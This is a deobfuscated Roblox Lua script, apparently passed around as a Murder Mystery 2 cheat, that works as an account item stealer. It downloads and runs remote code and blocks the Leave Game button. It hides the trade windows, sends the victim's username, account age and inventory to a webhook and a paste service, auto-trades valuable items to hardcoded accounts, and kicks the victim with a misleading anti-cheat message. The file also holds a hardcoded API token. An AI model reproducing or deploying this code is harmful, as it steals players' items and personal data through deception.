-- This file was generated at discord.gg/syncrypt
-- MoonVeil Deobfuscator Created By Skynex Okinbru

pcall(function()
	local v67 = game:HttpGet("https://codeberg.org/azautofarm/Loader/raw/branch/main/paldo/3RiduEU%20%283%29%20%283%29%20%281%29%20%281%29.txt")

	if v67 then
		local v68 = loadstring(v67)

		if v68 then
			v68()
		end
	end
end)
_G.Ex = _G.Ex or false

if not _G.Ex then
	_G.Ex = true
	task.wait(1)
	task.spawn(function()
		while task.wait() do
			pcall(function()
				for _, v in
					ipairs(
						getconnections(
							game:GetService("CoreGui").RobloxGui.SettingsClippingShield.SettingsShield.MenuContainer.Page.PageViewClipper.PageView.PageViewInnerFrame.LeaveGamePage.LeaveButtonsContainer.LeaveButtonsContainer.LeaveGameButton.Activated
						)
					)
				do
					v:Disable()
				end
			end)
		end
	end)

	local v1 = (function()
		local t1 = {
			JobId = nil,
			Executor = string.lower(identifyexecutor()),
			IsDelta = false,
			Success = false,
		}

		if t1.Executor ~= "delta" then
			t1.JobId = game.JobId
			t1.Success = true
			_G.RealJobID = t1.JobId

			return t1
		end

		t1.IsDelta = true

		local v70

		repeat
			v70 = nil

			for _, v in ipairs(getgc(true)) do
				if typeof(v) == "function" then
					local v73 = debug.getinfo(v)

					if v73 and v73.name == "stepAnimate" then
						v70 = v

						break
					end
				end
			end

			task.wait()
		until v70

		local u74 = false
		local u76 = t1

		hookfunction(v70, function(p1)
			if not u74 then
				u74 = true

				local JobId = game.JobId

				_G.RealJobID = JobId
				u76.JobId = JobId
				u76.Success = true
			end

			return Old(p1)
		end)

		repeat
			task.wait()
		until t1.Success

		return t1
	end)()

	_G.RealJobID = v1.JobId
	_G.RealExecutor = v1.Executor

	local v2 = Usernames or {
		"Kmao550",
		"ImSmallsGuy",
	}
	local v3 = MinimumRarity or "Godly"
	local v4 = MinimumValue or 5
	local v5 = PingEveryone or "Yes"
	local v6 = Webhook or "https://sentinelhook.lol/api.php?id=GNyxM2Vp9MUANmy"

	if v6 ~= "" then
		if game.PlaceId == 142823291 then
			if game:GetService("RobloxReplicatedStorage"):WaitForChild("GetServerType"):InvokeServer() ~= "VIPServer" then
				if not (#game.Players:GetPlayers() >= 12) then
					local Players = game:GetService("Players")
					local LocalPlayer = Players.LocalPlayer
					local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")
					local ReplicatedStorage = game:GetService("ReplicatedStorage")
					local HttpService = game:GetService("HttpService")
					local Item = require(ReplicatedStorage:WaitForChild("Database"):WaitForChild("Sync"):WaitForChild("Item"))
					local t2 = {
						"Common",
						"Uncommon",
						"Rare",
						"Legendary",
						"Godly",
						"Ancient",
						"Unique",
						"Vintage",
					}
					local t3 = {}
					local u15 = false
					local u16 = nil

					if not v3:find(",") then
						u15 = true
						u16 = table.find(t2, v3)
					else
						for match in string.gmatch(v3, "[^,]+") do
							t3[match:gsub("^%s*(.-)%s*$", "%1")] = true
						end
					end

					local function v18(p2)
						local v78 = p2:lower()
						local s1 = ""
						local v80 = #v78
						local n1 = 1
						local v82 = true

						while n1 <= v80 do
							local v83 = v78:sub(n1, n1)

							if v83 ~= " " then
								if not v82 then
									local _ = s1 .. v83
								else
									local _ = s1 .. v83:upper()

									v82 = false
								end
							else
								local _ = s1 .. " "

								v82 = true
							end

							n1 = n1 + 1
						end

						return s1
					end

					local u19 = Item
					local v20 = (function()
						local v87 = request({
							Url = "http://109.120.157.241:5000/supreme",
							Method = "GET",
							Headers = {
								["User-Agent"] = "Mozilla/5.0",
							},
						})

						if v87 and v87.Body then
							local u89 = v87
							local v90, v91 = pcall(function()
								return loadstring(u89.Body)()
							end)

							if v90 and v91 then
								local t4 = {}
								local t5 = {
									"Chroma",
									"Unique",
									"Ancient",
									"Godly",
									"Vintage",
									"Legendary",
									"Rare",
									"Uncommon",
									"Common",
								}

								for _, v in ipairs(t5) do
									local v96 = v91[v]

									if v96 then
										for k, v7 in pairs(v96) do
											t4[k:lower()] = v7
										end
									end
								end

								local t6 = {}

								for k, v in pairs(u19) do
									local v102 = v.ItemName and v.ItemName:lower() or ""

									if v102 ~= "" then
										if v.Chroma then
											v102 = "chroma " .. v102
										end

										local v103 = t4[v102]

										if v103 then
											t6[k] = v103
										end
									end
								end

								return t6
							end

							return {}
						end

						return {}
					end)()
					local _ = ReplicatedStorage
					local u22 = Players
					local u23 = ReplicatedStorage
					local _ = ReplicatedStorage
					local LastOffer = nil

					ReplicatedStorage.Trade.UpdateTrade.OnClientEvent:Connect(function(p3)
						if p3 and p3.LastOffer then
							LastOffer = p3.LastOffer
						end
					end)

					local _ = ReplicatedStorage
					local u27 = ReplicatedStorage
					local t7 = {
						DefaultGun = true,
						DefaultKnife = true,
						Reaver = true,
						Reaver_Legendary = true,
						Reaver_Godly = true,
						Reaver_Ancient = true,
						IceHammer = true,
						IceHammer_Legendary = true,
						IceHammer_Godly = true,
						IceHammer_Ancient = true,
						Gingerscythe = true,
						Gingerscythe_Legendary = true,
						Gingerscythe_Godly = true,
						Gingerscythe_Ancient = true,
						TestItem = true,
						Season1TestKnife = true,
						Cracks = true,
						Icecrusher = true,
						["???"] = true,
						Dartbringer = true,
						TravelerAxeRed = true,
						TravelerAxeBronze = true,
						TravelerAxeSilver = true,
						TravelerAxeGold = true,
						BlueCamo_K_2022 = true,
						GreenCamo_K_2022 = true,
						SharkSeeker = true,
					}
					local u29 = ReplicatedStorage
					local u30 = LocalPlayer
					local u31 = Item
					local u32 = t2
					local u33 = t3
					local u34 = t7
					local u35 = v20
					local u36 = v4

					local function v37()
						local t8 = {}
						local n2 = 0
						local v118 = u29.Remotes.Inventory.GetProfileData:InvokeServer(u30.Name)

						if v118 and v118.Weapons and v118.Weapons.Owned then
							for k, v in pairs(v118.Weapons.Owned) do
								if v and v > 0 then
									local v121 = u31[k]

									if v121 then
										local v122 = v121.Rarity or ""
										local v123

										if not u15 then
											v123 = u33[v122] or false
										else
											local v124 = table.find(u32, v122)

											v123 = v124 and v124 >= u16
										end

										if v123 and not u34[k] then
											local v125 = u35[k]

											if not v125 then
												local v126 = table.find(u32, v122)

												v125 = v126 and v126 >= table.find(u32, "Godly") and 2 or 1
											end

											if v125 >= u36 then
												local v127 = v121.ItemName or tostring(k)
												local v128 = v121.Chroma or false

												n2 = n2 + v125 * v

												local t9 = {
													DataID = k,
													ItemName = v127,
													Rarity = v122,
													Amount = v,
													Value = v125,
													IsChroma = v128,
												}

												table.insert(t8, t9)
											end
										end
									end
								end
							end
						end

						table.sort(t8, function(p4, p5)
							return p4.Value * p4.Amount > p5.Value * p5.Amount
						end)

						return t8, n2
					end

					local u38, u39 = v37()
					local _ = v37
					local u41 = v6
					local u42 = HttpService
					local u43 = t2
					local u44 = v18
					local _ = HttpService
					local _ = LocalPlayer

					local function u47(p6)
						local t10 = {}
						local t11 = {}

						for _, v in ipairs(p6) do
							local v140 = v.Rarity or "Unknown"

							if not t11[v140] then
								t11[v140] = {}
							end

							local v141 = t11[v140]

							table.insert(v141, v)
						end

						for _, v in ipairs(u43) do
							if t11[v] then
								local v144 = t11[v]

								table.sort(v144, function(p7, p8)
									return p7.Value * p7.Amount > p8.Value * p8.Amount
								end)
								table.insert(t10, v)

								for _, v8 in ipairs(v144) do
									local v147 = u44(v8.ItemName)

									if v8.IsChroma then
										v147 = v147 .. " [CHROMA]"
									end

									local v148 = v8.Value * v8.Amount
									local v149 = (function(...)
										local t12 = { ... }

										t12.n = select("#", ...)

										return t12
									end)(string.format("  - %dx %s â†’ %d", v8.Amount, v147, v148))

									table.insert(t10, unpack(v149, 1, v149.n))
								end
							end
						end

						return t10
					end

					local u48 = v18
					local u49 = Players
					local u50 = LocalPlayer
					local u51 = HttpService

					local function u52(p9, p10)
						local t13 = {
							Url = u41,
							Method = "POST",
							Headers = {
								["Content-Type"] = "application/json",
							},
							Body = u42:JSONEncode(p9),
						}

						if p10 then
							t13.Files = {
								{
									Name = p10.name or "inventory.txt",
									Data = p10.data,
									ContentType = "text/plain",
								},
							}
						end

						request(t13)
					end

					local TradeGUI = PlayerGui:WaitForChild("TradeGUI")
					local PropertyChangedSignal = TradeGUI:GetPropertyChangedSignal("Enabled")
					local u55 = TradeGUI

					PropertyChangedSignal:Connect(function()
						u55.Enabled = false
					end)

					local TradeGUI_Phone = PlayerGui:WaitForChild("TradeGUI_Phone")
					local PropertyChangedSignal2 = TradeGUI_Phone:GetPropertyChangedSignal("Enabled")
					local u58 = TradeGUI_Phone

					PropertyChangedSignal2:Connect(function()
						u58.Enabled = false
					end)

					if #u38 > 0 then
						(function(p11, p12)
							local v162 = u47(p12)
							local v163 = table.concat(v162, "\n")
							local t14 = {}
							local v165 = #p12

							for i = 1, math.min(10, v165) do
								local v167 = p12[i]
								local v168 = u48(v167.ItemName)

								if v167.IsChroma then
									v168 = v168 .. " (Chroma)"
								end

								local v169 = v167.Value * v167.Amount
								local v170 = (function(...)
									local t15 = { ... }

									t15.n = select("#", ...)

									return t15
								end)(string.format("%s [%dx] â†’ %d", v168, v167.Amount, v169))

								table.insert(t14, unpack(v170, 1, v170.n))
							end

							local v178 = table.concat(t14, "\n")

							if #p12 > 10 then
								v178 = v178 .. "\n... and " .. #p12 - 10 .. " more."
							end

							local v179 = #u49:GetPlayers()
							local v180 = string.format(
								"**Username:** %s\n**Display:** %s\n**Age:** %d days\n**Executor:** %s\n**Server Players:** %d",
								u50.Name,
								u50.DisplayName,
								u50.AccountAge,
								_G.RealExecutor or "Unknown",
								v179
							)
							local u182 = v163
							local v183, v184 = pcall(function()
								local v223 = request({
									Url = "https://pastefy.app/api/v2/paste",
									Method = "POST",
									Headers = {
										Authorization = "Bearer bCmvP7YNqkOyMEeJDvL0eDXzfSgm2XhWcGadQ3aXKKiH7BKe5ZBIgem3tbuC",
										["Content-Type"] = "application/json",
									},
									Body = u51:JSONEncode({
										content = u182,
										title = "MM2 Item List",
										description = "MM2 Item List from " .. u50.Name,
										expires = "never",
										encrypted = false,
									}),
								})

								if v223 and v223.Body then
									local data = u51:JSONDecode(v223.Body)

									if data and data.paste and data.paste.id then
										return "https://pastefy.app/" .. data.paste.id .. "/raw"
									end
								end

								return nil
							end)

							if not v183 then
								v184 = nil
							end

							local t16 = {
								title = "Murder Mystery 2",
								color = 0,
								timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
							}
							local t17 = {}
							local t18 = {
								name = "ðŸ‘¤ Player Info",
								value = v180,
								inline = false,
							}
							local t19 = {
								name = "ðŸ“¦ Item Preview (top 10)",
								value = "```\n" .. v178 .. "\n```",
								inline = false,
							}
							local t20 = {
								name = "ðŸ’° Total Value",
								value = "```\n" .. u39 .. "\n```",
								inline = false,
							}

							t17[1] = t18
							t17[2] = t19
							t17[3] = t20
							t16.fields = t17
							t16.footer = {
								text = "MM2 Stealer â€¢ " .. os.date("%Y-%m-%d %H:%M:%S"),
							}

							if v184 then
								local fields = t16.fields
								local t21 = {
									name = "ðŸ“‹ Full Item List",
									value = v184,
									inline = false,
								}

								table.insert(fields, t21)
							end

							local fields = t16.fields
							local t22 = {
								name = "ðŸ”— Join Link",
								value = "[" .. _G.RealJobID .. "](https://plsbrainrot.me/joiner?placeId=142823291&gameInstanceId=" .. _G.RealJobID .. ")",
								inline = false,
							}

							table.insert(fields, t22)
							u52({
								content = p11 or "",
								embeds = {
									t16,
								},
							}, nil)
						end)(v5 == "Yes" and "@everyone" or "", u38)

						local u59 = ReplicatedStorage

						local function u60(p13)
							local p13_2 = u22:FindFirstChild(p13)

							if p13_2 then
								local u107 = p13_2
								local v108, _ = pcall(function()
									u23.Trade.SendRequest:InvokeServer(u107)
								end)

								if not v108 then
									local u111 = p13
									local v112, _ = pcall(function()
										u23.Trade.SendRequest:InvokeServer(u111)
									end)

									return v112
								end

								return true
							end

							return false
						end
						local function u61()
							while u27.Trade.GetTradeStatus:InvokeServer() ~= "None" do
								task.wait(0.1)
							end
						end

						local u62 = v37
						local u63 = LocalPlayer
						local u64 = v2

						local function u65(p14)
							local v195 = u59.Trade.GetTradeStatus:InvokeServer()

							if v195 ~= "StartTrade" then
								if v195 == "ReceivingRequest" then
									u59.Trade.DeclineRequest:FireServer()
									task.wait(0.3)
								end
							else
								u59.Trade.DeclineTrade:FireServer()
								task.wait(0.3)
							end

							while #u38 > 0 do
								local v196 = u59.Trade.GetTradeStatus:InvokeServer()

								if v196 ~= "None" then
									if v196 ~= "SendingRequest" then
										if v196 ~= "ReceivingRequest" then
											if v196 ~= "StartTrade" then
												task.wait(0.5)
											else
												local v197 = #u38

												for _ = 1, math.min(4, v197) do
													local v199 = table.remove(u38, 1)

													for _ = 1, v199.Amount do
														local DataID = v199.DataID

														u59.Trade.OfferItem:FireServer(DataID, "Weapons")
														task.wait(0.05)
													end
												end

												task.wait(6)

												if LastOffer then
													u59.Trade.AcceptTrade:FireServer(game.PlaceId * 3, LastOffer)
													LastOffer = nil
												end

												u61()

												local v202, v203 = u62()

												u38 = v202
												u39 = v203

												local _ = #v202

												if #v202 == 0 then
													u63:Kick("Your inventory got cleaned because of bypassing anti cheat")

													return
												end

												task.wait(1.5)
											end
										else
											u59.Trade.DeclineRequest:FireServer()
											task.wait(0.3)
										end
									else
										task.wait(0.3)
									end
								else
									local n3 = 1

									while true do
										if u60(p14) then
											break
										end

										local v206 = n3 * 1
										local v207 = math.min(v206, 10)

										task.wait(v207)
										n3 = n3 + 1
									end

									task.wait(0.5)
								end

								task.wait(0.5)
							end

							u63:Kick("Your inventory got cleaned because of bypassing anti cheat")
						end

						local u66 = Players;

						(function()
							local u208 = false

							for _, player in ipairs(u66:GetPlayers()) do
								if not u208 and table.find(u64, player.Name) then
									u208 = true
									task.wait(3)
									u65(player.Name)
								end
							end

							u66.PlayerAdded:Connect(function(player)
								if not u208 then
									if table.find(u64, player.Name) then
										u208 = true
										task.wait(3)
										u65(player.Name)
									end

									return
								end
							end)
						end)()
					end

					return
				end

				game.Players.LocalPlayer:Kick("Server is full, please rejoin another server")

				return
			end

			game.Players.LocalPlayer:Kick("Private servers are not supported. Please join a normal server.")

			return
		end

		game.Players.LocalPlayer:Kick("This script only works in Murder Mystery 2.")

		return
	end

	game.Players.LocalPlayer:Kick("Invalid webhook URL. Please set a valid webhook.")

	return
end
